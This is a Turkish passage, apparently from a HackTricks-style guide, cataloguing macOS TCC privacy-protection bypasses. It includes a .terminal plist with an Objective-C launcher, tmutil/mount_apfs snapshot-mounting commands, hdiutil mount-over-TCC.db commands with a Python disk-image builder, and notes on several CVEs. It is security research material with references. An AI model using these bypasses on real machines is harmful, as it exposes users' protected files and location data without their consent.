## <span class="translation-source-anchor" id="açık-çağrılarla"></span><span class="translation-source-anchor" id="by-open-invocations"></span>open çağrılarıyla

Korumalı alan içindeyken bile **`open`** komutunu çağırmak mümkündür.

### <span class="translation-source-anchor" id="terminal-scriptleri"></span><span class="translation-source-anchor" id="terminal-scripts"></span>Terminal betikleri

Özellikle teknoloji alanında çalışanların kullandığı bilgisayarlarda terminale **Tam Disk Erişimi (FDA)** vermek oldukça yaygındır. Ayrıca bu erişimle **`.terminal`** betiklerini çalıştırmak mümkündür.

**`.terminal`** betikleri, yürütülecek komutun **`CommandString`** anahtarında belirtildiği aşağıdaki gibi plist dosyalarıdır:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Bir uygulama /tmp gibi bir konuma terminal betiği yazıp şu tür bir komutla çalıştırabilir:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="mount-ederek"></span><span class="translation-source-anchor" id="by-mounting"></span>Bağlama yoluyla

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-ve-yetki-yükseltme"></span><span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC atlatma ve ayrıcalık yükseltme

**Herhangi bir kullanıcı** (ayrıcalıksız olanlar bile) bir Time Machine anlık görüntüsü oluşturup bağlayabilir ve bu anlık görüntüdeki **TÜM dosyalara erişebilir** .\
Gerekli **tek ayrıcalık** , kullanılan uygulamanın (ör. `Terminal`) yönetici tarafından verilmesi gereken **Tam Disk Erişimi** (FDA) erişimine (`kTCCServiceSystemPolicyAllfiles`) sahip olmasıdır.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Daha ayrıntılı bir açıklamaya [**özgün raporda**](https://theevilbit.github.io/posts/cve_2020_9771/). ulaşabilirsiniz.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---tcc-dosyasının-üzerine-mount-etme"></span><span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 ve CVE-2021-30808 - TCC dosyasının üzerine bağlama

TCC DB dosyası korumalı olsa bile, dizine yeni bir TCC.db dosyası **bağlamak** mümkündü:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

[**Özgün yazıdaki**](https://theevilbit.github.io/posts/cve-2021-30808/) **istismarın tamamına** göz atın.<sup>[[21]](#references)</sup>

### CVE-2024-40855

[Özgün yazıda](https://www.kandji.io/blog/macos-audit-story-part2) açıklandığı gibi, bu CVE `diskarbitrationd` hizmetindeki bir açıktan yararlandı.<sup>[[16]](#references)</sup>

Herkese açık `DiskArbitration` çerçevesindeki `DADiskMountWithArgumentsCommon` işlevi güvenlik denetimlerini gerçekleştiriyordu. Ancak `diskarbitrationd` doğrudan çağrılarak bu denetimi atlatmak ve böylece yolda `../` öğeleriyle sembolik bağlantıları kullanmak mümkündür.

Bu, saldırganın `diskarbitrationd` hizmetinin `com.apple.private.security.storage-exempt.heritable` yetkisi sayesinde TCC veritabanının üzerine bağlama da dahil olmak üzere herhangi bir konuma istediği içeriği bağlamasına olanak tanıdı.

### asr

**`/usr/sbin/asr`** aracı, tüm diski kopyalayıp başka bir konuma bağlayarak TCC korumalarını atlatmaya olanak tanıyordu.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Konum Servisleri

Konum Servisleri, diğer servisler gibi bir TCC veritabanında **saklanmaz** . Bunları, kendi izin listesini **`/var/db/locationd/clients.plist`** dosyasında tutan `locationd` yönetir:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Her girdi, istemciye (paket kimliği veya yürütülebilir dosyanın yolu) göre anahtarlanır ve `Authorized`, `BundleId`, `Executable` ve `Registered` gibi alanlar içerir.<sup>[[4]](#references)</sup>

`clients.plist` dosyasının kendisi Sandbox/TCC tarafından korunur ve root olarak bile düzenlenemez — ancak **`/var/db/locationd/` dizini bağlanmaya karşı korunmuyordu**. Böylece root olarak çalışan bir saldırgan, kendi `clients.plist` dosyasını içeren (ikili dosyasının `Authorized` olarak işaretlendiği) bir disk görüntüsü oluşturabilir, bunu dizine bağlayabilir ve sahte izin listesinin etkinleşmesi için `locationd` hizmetini yeniden başlatabilirdi.<sup>[[3]](#references)</sup>

> [!TIP]
> Bu, yukarıdaki `hdiutil`/`mount` TCC atlatma yöntemleriyle aynı örüntüdür: *dosya* korunur, ancak dosyanın bulunduğu *dizin* korunmaz; dolayısıyla dosyayı değil, dizinin tamamını değiştirirsiniz.

## <span class="translation-source-anchor" id="başlangıç-uygulamalarıyla"></span><span class="translation-source-anchor" id="by-startup-apps"></span>Başlangıç uygulamaları üzerinden


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="grep-ile"></span><span class="translation-source-anchor" id="by-grep"></span>grep üzerinden

Bazı durumlarda dosyalar; e-posta adresleri, telefon numaraları, mesajlar gibi hassas bilgileri korumasız konumlarda saklar (Apple bunu güvenlik açığı olarak değerlendirir).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Yapay Tıklamalar

Bu artık çalışmıyor, ancak [**geçmişte çalışıyordu**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

[**CoreGraphics olaylarını**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf) kullanmanın başka bir yolu:<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [CVE-2020–9934: macOS Transparency, Consent, and Control (TCC) çerçevesini atlatma](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [macOS TCC Kullanıcı Gizliliği Korumalarını Yanlışlıkla ve Tasarımla Atlatma](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - TCC Konum Servislerini atlatma (özgün rapor)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Carmen Sandiego Dünyanın Neresinde: macOS'ta Konum Servislerini Kötüye Kullanma](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: TCC atlatma yöntemi iCloud'dan veri çalıyor](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (SQLITE_ENABLE_SQLLOG ortam değişkenleri)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - DYLD ortam değişkenlerine izin verme yetkisi](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Noter tasdiki: güçlendirilmiş çalışma zamanı](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [XCSSET zararlı yazılımında sıfırıncı gün TCC atlatma yöntemi keşfedildi](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "Mac'inizde Olan Mac'inizde Kalır, Apple'ın iCloud'unda mı?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Yeni macOS güvenlik açığı "powerdir", kullanıcı verilerine yetkisiz erişime yol açabilir](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Ana dizini değiştirerek TCC'yi atlatma (CVE-2020-27937)](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Müzik çalarak TCC'yi atlatma (CVE-2020-29621)](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Bir (Fire)fox'u nasıl soyarız](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - macOS'ta Telegram kullanarak TCC'yi atlatma](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Apple Güvenlik Açıklarını Ortaya Çıkarma: diskarbitrationd ve storagekitd Denetimi, Bölüm 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: Sentetik Tıklamalar ve CoreGraphics Olay Kancaları](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Kavram Kanıtı](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - OS X'te ortam değişkenlerini ayarlama](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: mount_apfs ile TCC atlatma ve ayrıcalık yükseltme](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: TCC veritabanının üzerine bağlama yoluyla TCC'yi atlatma](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [macOS Gizlilik Mekanizmalarını Atlatmanın 20'den Fazla Yolu](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [TCC'ye Karşı Nakavt Zaferi - MacOS Gizlilik Mekanizmalarını Atlatmanın 20'den Fazla YENİ Yolu](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Spotlight'tan Apple Intelligence'a — macOS yapay zekâsını besleyen verileri çalmak için bir 0day açığından yararlanma](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
